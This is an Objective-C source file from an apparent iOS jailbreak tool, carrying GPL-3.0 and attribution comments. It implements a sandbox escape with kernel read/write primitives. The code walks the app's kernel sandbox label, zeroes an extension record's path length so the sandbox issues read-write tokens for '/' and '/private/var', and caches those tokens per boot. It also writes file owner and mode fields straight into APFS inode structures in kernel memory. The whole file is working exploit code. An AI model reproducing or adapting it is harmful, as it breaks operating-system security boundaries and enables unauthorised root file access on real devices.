//
//  terminus_sbx.m
//  Terminus
//
//  Root sandbox extensions via Terminus KRW + APFS inode owner/mode writes.
//
//  Token method adapted from Terminus's sandbox_token.m (also shipped in
//  FilzaJailed27 by Huy Nguyen, Little_34306, under
//  terminus/krw/sandbox_token.m; everyone else is listed in that repo's
//  credits, https://github.com/34306/FilzaJailed27#credit).
//  GPL-3.0 for this Terminus-derived file; see
//  Engine/LICENSE-Terminus-GPL-3.0.txt and NOTICE-Terminus.txt.
//
//  How it works:
//  1. Consume an ordinary read-write extension for this app's own temporary
//     directory (the sandbox always lets an app do that).
//  2. Walk allproc -> proc -> proc_ro -> ucred -> cr_label -> sandbox ->
//     extension set and find that exact consumed extension record.
//  3. Set its path length to 0 with Terminus's exact-zero store. It becomes a
//     prefix of every path while held open only by our handle.
//  4. Ask libsandbox to issue real read-write extension tokens for "/" and
//     "/private/var", then release our temporary handle. Releasing the handle
//     makes the kernel unlink and free the modified record, so no patched
//     record outlives the call.
//  5. Consume the issued tokens in this process and keep their handles for
//     the rest of the process lifetime. The token strings are cached per boot
//     so a later launch of Terminus in the same boot can consume them without
//     running the kernel exploit again.
//
//  Sandbox extensions clear MAC (sandbox) checks, not Unix DAC. Root-owned
//  targets such as launchd's disabled.plist therefore also use the Terminus
//  APFS inode helpers below, which write exact bytes with stat verification.
//

#import "terminus_sbx.h"
#import "terminus_backend.h"
#import "kutils.h"
#import "krw.h"
#import "offsets.h"
#import "xpaci.h"
#import "../Utils/sandbox.h"
extern void log_user(const char *fmt, ...);

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <pthread.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <unistd.h>

static NSString * const kTSReadWriteClass = @"com.apple.app-sandbox.read-write";
static NSString * const kTSTokenCacheKey = @"TerminusRootFileTokens";
static void TSSaveTokens(NSDictionary<NSString *, NSString *> *tokens);

// The token strings are the only part of a sandbox grant that can outlive the
// issuing process in the same boot. Keep them in a protected file rather than
// relying on cfprefsd flushing UserDefaults before a SpringBoard respring.
static NSString *TSTokenCachePath(void)
{
    static NSString *path = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        NSArray<NSURL *> *support = [[NSFileManager defaultManager]
            URLsForDirectory:NSApplicationSupportDirectory inDomains:NSUserDomainMask];
        NSURL *directory = [support.firstObject URLByAppendingPathComponent:@"Samae" isDirectory:YES];
        [[NSFileManager defaultManager] createDirectoryAtURL:directory
                                 withIntermediateDirectories:YES
                                                  attributes:nil error:NULL];
        path = [[directory URLByAppendingPathComponent:@"TerminusRootFileTokens.plist"] path];
    });
    return path;
}

static NSDictionary<NSString *, id> *TSReadTokenCache(void)
{
    NSString *path = TSTokenCachePath();
    NSData *data = path.length ? [NSData dataWithContentsOfFile:path] : nil;
    if (data.length > 0) {
        id plist = [NSPropertyListSerialization propertyListWithData:data
                                                             options:0
                                                              format:NULL
                                                               error:NULL];
        if ([plist isKindOfClass:NSDictionary.class]) return plist;
    }
    // One-release fallback for tokens written by an earlier Samae build.
    return [[NSUserDefaults standardUserDefaults] dictionaryForKey:kTSTokenCacheKey];
}

static void TSRemoveTokenCache(void)
{
    NSString *path = TSTokenCachePath();
    if (path.length) unlink(path.fileSystemRepresentation);
    [[NSUserDefaults standardUserDefaults] removeObjectForKey:kTSTokenCacheKey];
    [[NSUserDefaults standardUserDefaults] synchronize];
}

static BOOL TSWriteTokenCache(NSDictionary<NSString *, id> *cache)
{
    if (![cache isKindOfClass:NSDictionary.class] || cache.count == 0) return NO;
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:cache
                                                              format:NSPropertyListBinaryFormat_v1_0
                                                             options:0 error:NULL];
    NSString *path = TSTokenCachePath();
    if (!data || !path.length) return NO;
    NSDataWritingOptions options = NSDataWritingAtomic;
#if TARGET_OS_IOS
    options |= NSDataWritingFileProtectionCompleteUntilFirstUserAuthentication;
#endif
    BOOL written = [data writeToFile:path options:options error:NULL];
    if (!written) return NO;
    chmod(path.fileSystemRepresentation, 0600);
    NSURL *url = [NSURL fileURLWithPath:path];
    [url setResourceValue:@YES forKey:NSURLIsExcludedFromBackupKey error:NULL];
    [[NSUserDefaults standardUserDefaults] removeObjectForKey:kTSTokenCacheKey];
    [[NSUserDefaults standardUserDefaults] synchronize];
    return YES;
}

// com.apple.security.sandbox layout on iOS 27.0 - 27.2.1 (same constants in
// Terminus's sandbox_token.m and the upstream sandbox helper).
static const uint64_t kSandboxExtensionSetOffset = 0x10;
static const unsigned kExtensionBucketCount = 9;
static const uint64_t kClassNodeNextOffset = 0x00;
static const uint64_t kClassNodeListOffset = 0x08;
static const uint64_t kExtensionNextOffset = 0x00;
static const uint64_t kExtensionTypeOffset = 0x36;
static const uint64_t kExtensionPathOffset = 0x40;
static const uint64_t kExtensionLengthOffset = 0x48;
static const unsigned kMaximumListLength = 4096;

// Verified APFS fsnode offsets (research/apfs_fsnode.h and sandbox_token.m).
static const uint64_t kFsnodeInoOffset = 0x08;
static const uint64_t kFsnodeOwnerOffset = 0x80;   // uid32, gid32
static const uint64_t kFsnodeModeOffset = 0x88;    // mode16

static pthread_mutex_t gTSTokenLock = PTHREAD_MUTEX_INITIALIZER;
static BOOL gTSEscaped = NO;
static NSMutableArray<NSNumber *> *gTSHeldHandles;

static BOOL TSIsKernelPointer(uint64_t address)
{
    if (!address) return NO;
    return is_kaddr_valid(address);
}

static BOOL TSRead(uint64_t address, void *out, size_t size)
{
    if (!out || size == 0 || !TSIsKernelPointer(address)) return NO;
    return terminus_backend_read(address, out, size) == 0;
}

// Reads a kernel pointer that may legitimately be NULL (list heads, next links).
static BOOL TSReadPointerOrNull(uint64_t address, uint64_t *out)
{
    uint64_t raw = 0;
    if (!TSRead(address, &raw, sizeof(raw))) return NO;
    if (!raw) { *out = 0; return YES; }
    uint64_t value = kptr_strip(raw);
    if (!TSIsKernelPointer(value)) return NO;
    *out = value;
    return YES;
}

// Reads a non-NULL kernel pointer (proc, ucred, vnode, fsnode, ...).
static BOOL TSReadPointer(uint64_t address, uint64_t *out)
{
    uint64_t value = 0;
    if (!TSReadPointerOrNull(address, &value) || !value) return NO;
    *out = value;
    return YES;
}

static BOOL TSSamePointer(uint64_t a, uint64_t b)
{
    return a && b && ((a ^ b) & 0x0000FFFFFFFFFFFFULL) == 0;
}

static NSString *TSBootSessionUUID(void)
{
    char value[128] = {0};
    size_t size = sizeof(value) - 1;
    if (sysctlbyname("kern.bootsessionuuid", value, &size, NULL, 0) == 0 && size > 0)
        return @(value);
    return nil;
}

static BOOL TSVerifyRootAccess(void)
{
    pid_t pid = getpid();
    enum sandbox_filter_type flags = SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT;
    if (sandbox_check(pid, "file-read-data", flags, "/") != 0) return NO;
    if (sandbox_check(pid, "file-write-data", flags, "/private/var") != 0) return NO;
    // Non-destructive real filesystem proof, not only the sandbox_check cache.
    DIR *dir = opendir("/private/var/db/com.apple.xpc.launchd");
    if (!dir) dir = opendir("/private/var/db");
    if (!dir) return NO;
    closedir(dir);
    return YES;
}

// Releases only the handles from a failed attempt. A handle that cannot be
// released stays tracked: losing it would leave an extension installed with
// no way to release it at teardown.
static void TSReleaseAttemptHandles(NSArray<NSNumber *> *handles)
{
    if (!gTSHeldHandles) return;
    for (NSNumber *number in handles) {
        int64_t handle = number.longLongValue;
        int released = sandbox_extension_release(handle);
        if (released == 0) {
            [gTSHeldHandles removeObject:number];
        } else {
            log_user("[SBX-T] failed to release handle %lld (ret=%d); keeping it tracked\n",
                     (long long)handle, released);
        }
    }
}

static NSUInteger TSConsumeTokens(NSDictionary<NSString *, NSString *> *tokens,
                                  NSMutableArray<NSNumber *> *attemptHandles)
{
    if (![tokens isKindOfClass:NSDictionary.class] || !tokens.count) return 0;
    if (!gTSHeldHandles) gTSHeldHandles = [NSMutableArray array];
    NSUInteger count = 0;
    for (NSString *path in tokens.allKeys) {
        NSString *token = tokens[path];
        if (![token isKindOfClass:NSString.class] || !token.length) continue;
        int64_t handle = sandbox_extension_consume(token.UTF8String);
        log_user("[SBX-T] consume %s -> %lld\n", path.UTF8String, (long long)handle);
        if (handle >= 0) {
            [gTSHeldHandles addObject:@(handle)];
            if (attemptHandles) [attemptHandles addObject:@(handle)];
            count++;
        }
    }
    return count;
}

static BOOL TSConsumeCachedTokens(void)
{
    NSDictionary *cache = TSReadTokenCache();
    NSString *boot = TSBootSessionUUID();
    if (!cache || !boot || ![cache[@"boot"] isEqual:boot]) return NO;
    NSDictionary *tokens = cache[@"tokens"];
    if (![tokens isKindOfClass:NSDictionary.class] || !tokens.count) return NO;
    log_user("[SBX-T] trying cached tokens from this boot (%lu)\n", (unsigned long)tokens.count);
    NSMutableArray<NSNumber *> *attemptHandles = [NSMutableArray array];
    BOOL ok = TSConsumeTokens(tokens, attemptHandles) > 0 && TSVerifyRootAccess();
    if (!ok) {
        TSReleaseAttemptHandles(attemptHandles);
        TSRemoveTokenCache();
        log_user("[SBX-T] cached tokens did not restore access; released the attempt and cleared the cache\n");
        return NO;
    }
    // Migrate an older UserDefaults copy into the protected file and drop the
    // preferences copy so a cfprefsd restart cannot lose the session cache.
    TSSaveTokens(tokens);
    return YES;
}

static void TSSaveTokens(NSDictionary<NSString *, NSString *> *tokens)
{
    NSString *boot = TSBootSessionUUID();
    if (!boot || !tokens.count) return;
    BOOL written = TSWriteTokenCache(@{ @"boot": boot, @"tokens": tokens });
    if (!written) {
        // Keep the old store as a fallback if the protected file cannot be
        // written (for example on a read-only test container).
        [[NSUserDefaults standardUserDefaults] setObject:@{ @"boot": boot, @"tokens": tokens }
                                                  forKey:kTSTokenCacheKey];
        [[NSUserDefaults standardUserDefaults] synchronize];
    }
}

static uint64_t TSFindSelfProc(void)
{
    uint64_t cached = proc_self();
    uint32_t pid = 0;
    if (cached && TSIsKernelPointer(cached) &&
        terminus_backend_read(cached + off_proc_p_pid, &pid, sizeof(pid)) == 0 &&
        pid == (uint32_t)getpid()) {
        return cached;
    }
    return 0;   // proc_self() already tried every way to find it
}

static BOOL TSFindOwnExtension(uint64_t set, const char *path, uint64_t *extensionOut)
{
    const uint64_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < kExtensionBucketCount; bucket++) {
        uint64_t node = 0;
        if (!TSReadPointerOrNull(set + 8 * bucket, &node)) return NO;
        for (unsigned n = 0; node && n < kMaximumListLength; n++) {
            uint64_t extension = 0;
            if (!TSReadPointerOrNull(node + kClassNodeListOffset, &extension)) return NO;
            for (unsigned e = 0; extension && e < kMaximumListLength; e++) {
                uint8_t type = 0xff;
                uint64_t pathPtr = 0, length = 0;
                if (!TSRead(extension + kExtensionTypeOffset, &type, 1)) return NO;
                if (type == 0) {
                    if (!TSRead(extension + kExtensionPathOffset, &pathPtr, sizeof(pathPtr)) ||
                        !TSRead(extension + kExtensionLengthOffset, &length, sizeof(length))) {
                        return NO;
                    }
                    if (length == wanted && wanted > 0 && wanted < PATH_MAX) {
                        char stored[PATH_MAX] = {0};
                        uint64_t cleanPath = kptr_strip(pathPtr);
                        if (TSRead(cleanPath, stored, (size_t)wanted) &&
                            memcmp(stored, path, (size_t)wanted) == 0) {
                            *extensionOut = extension;
                            return YES;
                        }
                    }
                }
                uint64_t next = 0;
                if (!TSReadPointerOrNull(extension + kExtensionNextOffset, &next)) return NO;
                extension = next;
            }
            uint64_t nextNode = 0;
            if (!TSReadPointerOrNull(node + kClassNodeNextOffset, &nextNode)) return NO;
            node = nextNode;
        }
    }
    return NO;
}

// Writes a 64-bit extension length and proves it landed. The generic buffer
// write can touch neighbouring MTE-tagged memory; upstream Terminus allows it
// only on non-MTE hardware, so on MTE phones the exact store is the only route.
static BOOL TSWriteExtensionLength(uint64_t extension, uint64_t value)
{
    const uint64_t address = extension + kExtensionLengthOffset;
    if (terminus_backend_kwrite64_exact(address, value) != 0) {
        if (gKernelUsesMTE) return NO;
        if (terminus_backend_write(address, &value, sizeof(value)) != 0) return NO;
    }
    // The ANE store can publish after the carrier load returns: read back
    // with a short pause and re-issue once on the second miss.
    uint64_t check = ~0ULL;
    for (int attempt = 0; attempt < 4; attempt++) {
        if (!TSRead(address, &check, sizeof(check))) return NO;
        if (check == value) return YES;
        usleep(900 * 1000);
        if (attempt != 1) continue;
        if (terminus_backend_kwrite64_exact(address, value) != 0) {
            if (gKernelUsesMTE) return NO;
            if (terminus_backend_write(address, &value, sizeof(value)) != 0) return NO;
        }
    }
    log_user("[SBX-T] length readback %#llx after writing %#llx\n",
             check, value);
    return NO;
}

static BOOL TSClearLength(uint64_t extension, uint64_t *originalLength)
{
    uint64_t original = 0;
    if (!TSRead(extension + kExtensionLengthOffset, &original, sizeof(original))) return NO;
    if (originalLength) *originalLength = original;
    return TSWriteExtensionLength(extension, 0);
}

bool terminus_sbx_is_escaped(void)
{
    return gTSEscaped && TSVerifyRootAccess();
}

static bool TSEscapeLocked(NSString **error)
{
    if (TSVerifyRootAccess()) {
        gTSEscaped = YES;
        return YES;
    }
    if (TSConsumeCachedTokens()) {
        gTSEscaped = YES;
        return YES;
    }
    if (!terminus_backend_is_active() || !terminus_backend_is_ready()) {
        if (error) *error = @"Kernel access isn't active yet. Run the chain first.";
        return NO;
    }
    if (!terminus_backend_resume_bulk_reads()) {
        if (error) *error = @"Restart your device, then run again.";
        return NO;
    }

    // 1. Own temporary-directory extension (issuable by our sandbox).
    char resolved[PATH_MAX] = {0};
    NSString *temporary = [NSTemporaryDirectory() stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    char ownPath[PATH_MAX] = {0};
    snprintf(ownPath, sizeof(ownPath), "%s", own);
    size_t ownLength = strlen(ownPath);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') ownPath[--ownLength] = 0;

    char *ownToken = sandbox_extension_issue_file(kTSReadWriteClass.UTF8String, ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        if (error) *error = @"Could not consume Samae's own container extension.";
        log_user("[SBX-T] own extension failed errno=%d\n", errno);
        return NO;
    }
    if (!gTSHeldHandles) gTSHeldHandles = [NSMutableArray array];
    [gTSHeldHandles addObject:@(handle)];   // removed again before release below

    BOOL patched = NO;
    uint64_t originalLength = UINT64_MAX;   // only restored when read succeeded
    NSMutableDictionary<NSString *, NSString *> *tokens = [NSMutableDictionary dictionary];

    // 2-3. Locate the record and clear its path length.
    uint64_t proc = TSFindSelfProc(), ro = 0, backref = 0, cred = 0, label = 0;
    uint64_t sandbox = 0, set = 0, extension = 0;
    if (!proc) {
        if (error) *error = @"Could not find Samae's kernel process record.";
    } else if (!TSReadPointer(proc + off_proc_p_proc_ro, &ro) ||
               !TSReadPointer(ro, &backref) || !TSSamePointer(backref, proc)) {
        if (error) *error = @"proc_ro layout check failed; nothing was changed.";
    } else if (!TSReadPointer(ro + off_proc_ro_p_ucred, &cred) ||
               !TSReadPointer(cred + off_ucred_cr_label, &label) ||
               !TSReadPointer(label + off_label_l_perpolicy_sandbox, &sandbox) ||
               !TSReadPointer(sandbox + kSandboxExtensionSetOffset, &set)) {
        if (error) *error = @"Could not walk Samae's sandbox label; nothing was changed.";
    } else if (!TSFindOwnExtension(set, ownPath, &extension)) {
        if (error) *error = @"Own sandbox extension record was not found; nothing was changed.";
    } else if (!TSClearLength(extension, &originalLength)) {
        if (error) *error = @"Could not clear the temporary extension's path length.";
    } else {
        patched = YES;
        for (NSString *path in @[ @"/", @"/private/var" ]) {
            errno = 0;
            char *token = sandbox_extension_issue_file(kTSReadWriteClass.UTF8String,
                                                       path.fileSystemRepresentation, 0);
            if (token) {
                tokens[path] = @(token);
                free(token);
            } else {
                log_user("[SBX-T] token for %s refused errno=%d\n", path.UTF8String, errno);
            }
        }
    }

    // 4. Release the temporary handle: the kernel unlinks and frees the record.
    // If a release ever fails, put the original length back so the record
    // cannot stay behind matching every path; keep the handle tracked too.
    int released = sandbox_extension_release(handle);
    if (released == 0) {
        [gTSHeldHandles removeObject:@(handle)];
    } else {
        BOOL restored = extension != 0 && originalLength != UINT64_MAX &&
                        TSWriteExtensionLength(extension, originalLength);
        log_user("[SBX-T] own handle release failed ret=%d; original length restore=%d\n",
                 released, restored);
        if (!restored) {
            if (error) *error = @"The temporary sandbox extension could not be released or restored.";
            return NO;
        }
    }
    log_user("[SBX-T] patched=%d issued=%lu own handle release ret=%d\n",
           patched, (unsigned long)tokens.count, released);

    if (!tokens.count) {
        if (error && !*error) *error = @"The sandbox refused root file tokens.";
        return NO;
    }

    // 5. Consume into this process and prove real access. A failed proof
    // releases exactly the handles this attempt installed.
    NSMutableArray<NSNumber *> *attemptHandles = [NSMutableArray array];
    TSConsumeTokens(tokens, attemptHandles);
    if (!TSVerifyRootAccess()) {
        TSReleaseAttemptHandles(attemptHandles);
        if (error) *error = @"Tokens were issued, but filesystem access is still denied.";
        return NO;
    }
    TSSaveTokens(tokens);
    gTSEscaped = YES;
    return YES;
}

bool terminus_sbx_escape(NSString **error)
{
    if (error) *error = nil;
    pthread_mutex_lock(&gTSTokenLock);
    bool ok = TSEscapeLocked(error);
    pthread_mutex_unlock(&gTSTokenLock);
    return ok;
}

#pragma mark - Terminus APFS inode helpers

static uint64_t TSVnodeForDescriptor(uint64_t proc, int fd)
{
    if (proc == 0 || fd < 0) return 0;
    uint64_t ofiles = 0, fileproc = 0, glob = 0, vnode = 0;
    if (!TSReadPointer(proc + off_proc_p_fd + off_filedesc_fd_ofiles, &ofiles) ||
        !TSReadPointer(ofiles + 8ULL * (uint64_t)fd, &fileproc) ||
        !TSReadPointer(fileproc + off_fileproc_fp_glob, &glob) ||
        !TSReadPointer(glob + off_fileglob_fg_data, &vnode)) return 0;
    return vnode;
}

// Kernel-read inode/owner/mode must equal what stat() reports, proving the
// fsnode layout and that we found the exact inode before touching it.
static BOOL TSFsnodeMatches(uint64_t fsnode, const struct stat *st)
{
    if (!TSIsKernelPointer(fsnode) || !st) return NO;
    uint64_t ino = 0;
    uint32_t uid = 0, gid = 0;
    uint16_t mode = 0;
    if (!TSRead(fsnode + kFsnodeInoOffset, &ino, sizeof(ino)) ||
        !TSRead(fsnode + kFsnodeOwnerOffset, &uid, sizeof(uid)) ||
        !TSRead(fsnode + kFsnodeOwnerOffset + 4, &gid, sizeof(gid)) ||
        !TSRead(fsnode + kFsnodeModeOffset, &mode, sizeof(mode))) return NO;
    return ino == (uint64_t)st->st_ino && uid == (uint32_t)st->st_uid &&
           gid == (uint32_t)st->st_gid && mode == (uint16_t)st->st_mode;
}

// Finds fsnode for an already-lstat()ed path. Keeps either *outFd (the file's
// own open descriptor) or *outParentFd open until the caller finishes and
// calls TSClosePinFds, so the vnode cannot be reclaimed underneath us.
static BOOL TSFsnodeForPath(const char *path, uint64_t proc, const struct stat *st,
                            uint64_t *outFsnode, int *outFd, int *outParentFd)
{
    *outFsnode = 0;
    *outFd = -1;
    *outParentFd = -1;

    int fd = open(path, O_RDONLY | O_NOFOLLOW);
    if (fd >= 0) {
        struct stat opened = {0};
        uint64_t vnode = 0, fsnode = 0;
        if (fstat(fd, &opened) == 0 && opened.st_ino == st->st_ino &&
            opened.st_dev == st->st_dev &&
            (vnode = TSVnodeForDescriptor(proc, fd)) != 0 &&
            TSReadPointer(vnode + off_vnode_v_data, &fsnode)) {
            if (TSFsnodeMatches(fsnode, st)) {
                *outFsnode = fsnode;
                *outFd = fd;   // caller closes via TSClosePinFds
                return YES;
            }
        }
        close(fd);
        return NO;   // opened object isn't the lstat()ed inode: refuse to write
    }

    // Not openable (mode 0700/0600 of another user): parent name-cache lookup.
    NSString *parent = [[[NSString alloc] initWithUTF8String:path] stringByDeletingLastPathComponent];
    int parentFd = open(parent.fileSystemRepresentation, O_RDONLY | O_DIRECTORY | O_NOFOLLOW);
    if (parentFd < 0) return NO;

    uint64_t parentVnode = TSVnodeForDescriptor(proc, parentFd), entry = 0;
    BOOL found = NO;
    if (parentVnode && TSReadPointerOrNull(parentVnode + off_vnode_v_ncchildren_tqh_first, &entry)) {
        for (unsigned i = 0; entry && i < 512; i++) {
            uint64_t vp = 0, fsnode = 0, next = 0;
            if (!TSReadPointer(entry + off_namecache_nc_vp, &vp)) break;
            if (TSIsKernelPointer(vp) &&
                TSReadPointerOrNull(vp + off_vnode_v_data, &fsnode) && fsnode) {
                uint64_t ino = 0;
                if (TSRead(fsnode + kFsnodeInoOffset, &ino, sizeof(ino)) &&
                    ino == (uint64_t)st->st_ino && TSFsnodeMatches(fsnode, st)) {
                    *outFsnode = fsnode;
                    *outParentFd = parentFd;
                    found = YES;
                    break;
                }
            }
            if (!TSReadPointerOrNull(entry + off_namecache_nc_child_tqe_next, &next) || next == entry) break;
            entry = next;
        }
    }
    if (!found) close(parentFd);
    return found;
}

static void TSClosePinFds(int fd, int parentFd)
{
    if (fd >= 0) close(fd);
    if (parentFd >= 0) close(parentFd);
}

static uint64_t TSWriteSelfProcOrZero(void)
{
    return TSFindSelfProc();
}

int terminus_apfs_chown(const char *path, uid_t uid, gid_t gid)
{
    if (!path) return -1;
    struct stat before = {0};
    if (lstat(path, &before) != 0 || S_ISLNK(before.st_mode)) return -1;
    if (before.st_uid == uid && (gid == (gid_t)-1 || before.st_gid == gid)) return 0;

    struct statfs volume = {0};
    if (statfs(path, &volume) != 0 || (volume.f_flags & MNT_RDONLY) ||
        strcmp(volume.f_fstypename, "apfs") != 0) {
        log_user("[APFS-T] chown skipped on read-only/non-APFS volume: %s\n", path);
        return -1;
    }

    int rc = -1, fd = -1, parentFd = -1;
    uint64_t fsnode = 0;
    pthread_mutex_lock(&gTSTokenLock);
    if (!terminus_backend_is_active() || !terminus_backend_is_ready() ||
        !terminus_backend_resume_bulk_reads()) goto done;
    uint64_t proc = TSWriteSelfProcOrZero();
    if (!proc || !TSFsnodeForPath(path, proc, &before, &fsnode, &fd, &parentFd)) {
        log_user("[APFS-T] chown: no verified fsnode for %s\n", path);
        goto done;
    }

    const uint32_t newGroup = gid != (gid_t)-1 ? (uint32_t)gid : (uint32_t)before.st_gid;
    const uint64_t value = (uint64_t)uid | ((uint64_t)newGroup << 32);
    int ws = terminus_backend_write(fsnode + kFsnodeOwnerOffset, &value, sizeof(value));
    struct stat after = {0};
    if (ws == 0) {
        sync();
        if (lstat(path, &after) == 0 && after.st_uid == uid &&
            (gid == (gid_t)-1 || after.st_gid == gid)) {
            rc = 0;
        }
    }
    if (rc != 0) {
        log_user("[APFS-T] chown failed for %s: kernel write status=%d, stat after uid=%u gid=%u (wanted %u:%u)\n",
                 path, ws, after.st_uid, after.st_gid, (unsigned)uid, (unsigned)(gid != (gid_t)-1 ? gid : before.st_gid));
    }
done:
    TSClosePinFds(fd, parentFd);
    pthread_mutex_unlock(&gTSTokenLock);
    return rc;
}

int terminus_apfs_chmod(const char *path, mode_t mode)
{
    if (!path) return -1;
    struct stat before = {0};
    if (lstat(path, &before) != 0 || S_ISLNK(before.st_mode)) return -1;
    // A mode write must never retype the inode. Reject an explicit type that
    // differs from what lstat() saw (e.g. S_IFREG passed for a directory).
    mode_t existingType = before.st_mode & S_IFMT;
    mode_t requestedType = mode & S_IFMT;
    if (requestedType && requestedType != existingType) {
        log_user("[APFS-T] chmod refusing type change for %s: %#o -> %#o\n",
                 path, existingType, requestedType);
        return -1;
    }
    // Callers sometimes pass permission bits only (recorded mode & 07777);
    // preserve the inode's own type bits in that case.
    mode_t wanted = mode & 07777;
    mode_t typeBits = requestedType ? requestedType : existingType;
    uint16_t mode16 = (uint16_t)(typeBits | wanted);
    if (((uint16_t)before.st_mode & 0xffff) == mode16) return 0;

    struct statfs volume = {0};
    if (statfs(path, &volume) != 0 || (volume.f_flags & MNT_RDONLY) ||
        strcmp(volume.f_fstypename, "apfs") != 0) {
        return -1;
    }

    int rc = -1, fd = -1, parentFd = -1;
    uint64_t fsnode = 0;
    pthread_mutex_lock(&gTSTokenLock);
    if (!terminus_backend_is_active() || !terminus_backend_is_ready() ||
        !terminus_backend_resume_bulk_reads()) goto done;
    uint64_t proc = TSWriteSelfProcOrZero();
    if (!proc || !TSFsnodeForPath(path, proc, &before, &fsnode, &fd, &parentFd)) {
        log_user("[APFS-T] chmod: no verified fsnode for %s\n", path);
        goto done;
    }

    int ws = terminus_backend_write(fsnode + kFsnodeModeOffset, &mode16, sizeof(mode16));
    struct stat after = {0};
    if (ws == 0) {
        sync();
        if (lstat(path, &after) == 0 && (uint16_t)after.st_mode == mode16) rc = 0;
    }
    if (rc != 0) {
        log_user("[APFS-T] chmod failed for %s: kernel write status=%d, stat mode after=%#x wanted=%#x\n",
                 path, ws, (unsigned)after.st_mode, (unsigned)mode16);
    }
done:
    TSClosePinFds(fd, parentFd);
    pthread_mutex_unlock(&gTSTokenLock);
    return rc;
}

// Issues and consumes a read-write sandbox extension for one exact path.
// Used when the broad /private/var token is not enough for a protected
// subtree (for example another app's bundle under Bundle/Application). The
// handle is kept for the process lifetime alongside the other root tokens.
bool terminus_sbx_grant_path(const char *path, NSString **error)
{
    if (!path || !path[0]) return false;
    errno = 0;
    char *token = sandbox_extension_issue_file(kTSReadWriteClass.UTF8String, path, 0);
    if (!token) {
        if (error) *error = [NSString stringWithFormat:@"issue refused errno=%d", errno];
        log_user("[SBX-T] grant path=%s issue refused errno=%d\n", path, errno);
        return false;
    }
    errno = 0;
    int64_t handle = sandbox_extension_consume(token);
    free(token);
    if (handle < 0) {
        if (error) *error = [NSString stringWithFormat:@"consume refused errno=%d", errno];
        log_user("[SBX-T] grant path=%s consume refused errno=%d\n", path, errno);
        return false;
    }
    log_user("[SBX-T] grant path=%s handle=%lld\n", path, (long long)handle);
    pthread_mutex_lock(&gTSTokenLock);
    if (!gTSHeldHandles) gTSHeldHandles = [NSMutableArray array];
    [gTSHeldHandles addObject:@(handle)];
    pthread_mutex_unlock(&gTSTokenLock);
    return true;
}
